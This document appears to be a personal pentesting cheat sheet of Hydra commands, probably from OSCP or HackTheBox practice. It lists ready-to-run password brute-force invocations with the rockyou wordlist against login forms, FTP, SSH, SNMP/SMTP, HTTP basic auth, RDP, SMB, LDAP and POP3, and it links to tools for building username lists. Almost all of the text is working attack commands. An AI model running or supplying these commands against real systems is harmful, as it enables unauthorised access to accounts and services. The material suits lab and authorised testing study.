# Hydra

### http-post-form
`hydra -l name -P rockyou.txt $ip http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect" -V`

```bash
hydra -L usernames.txt -P passwords.txt -f -v 10.10.33.144 http-post-form "/login.php:username=^USER^&password=^PASS^:Please enter the correct credentials"
```

### ftp
`hydra -t 4 -l name -P rockyou.txt -vV $ip ftp -s non-default-port`

`-t 4` 4 are parallel connections per target

### ssh
`hydra -l molly -P rockyou.txt $ip ssh -V `

### snmp, smtp
`hydra -P rockyou.txt -v $ip snmp/smtp`

### popup box
`hydra -l bob -P rockyou.txt $ip http-get /protected`

The trick here is to separately set the IP and PATH

### RDP
`hydra -t 1 -V -f -l administrator -P rockyou.txt rdp://$ip`

### SMB, LDAP, POP3
`hydra -L users.txt -P rockyou.txt $ip smb/ldap2/pop3 -V -f`

# Build username list
* https://github.com/A1vinSmith/OSCP-PWK/blob/master/HackTheBox/Windows/Active%20Directory/Sauna/README.md#username-anarchy-from-website-as-source
* https://github.com/A1vinSmith/username-anarchy?organization=A1vinSmith&organization=A1vinSmith

### Tips
Try ZAP, Burp or Wfuzz as backup

